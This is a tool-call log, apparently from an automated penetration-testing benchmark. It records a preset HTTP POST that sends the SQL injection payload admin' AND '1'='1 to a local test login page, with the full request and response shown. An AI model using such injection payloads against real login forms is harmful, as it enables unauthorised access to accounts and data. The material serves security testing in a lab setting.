# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: login_with_sqli_bypass
- **Call ID**: 3EMDlN26ihjNWOcUWXwsxljVfRP

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin' AND '1'='1&password=anything&submit=submit
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32797/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32797/index.php)
[info] request packet (317 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32797
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 68

username=admin%27+AND+%271%27%3D%271&password=anything&submit=submit
[info] remote 127.0.0.1:32797 is open
[info] dns: 257ns, connect: 230.133µs, server: 2.694201ms, total: 3.50216ms
[info] response: HTTP/1.1 200 OK (body size: 23)
[info] request packet [size:317] saved to /home/djx/yakit-projects/temp/http-request-1697371823.txt
[info] response packet [size:339] saved to /home/djx/yakit-projects/temp/http-response-566228677.txt
[info] response packet (339 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 14:48:14 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=pdm34d2rqvbql9fpjr2lbruecb; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=utf-8
Content-Length: 23

{"response":"password"}
``````````

## STDERR

(empty)
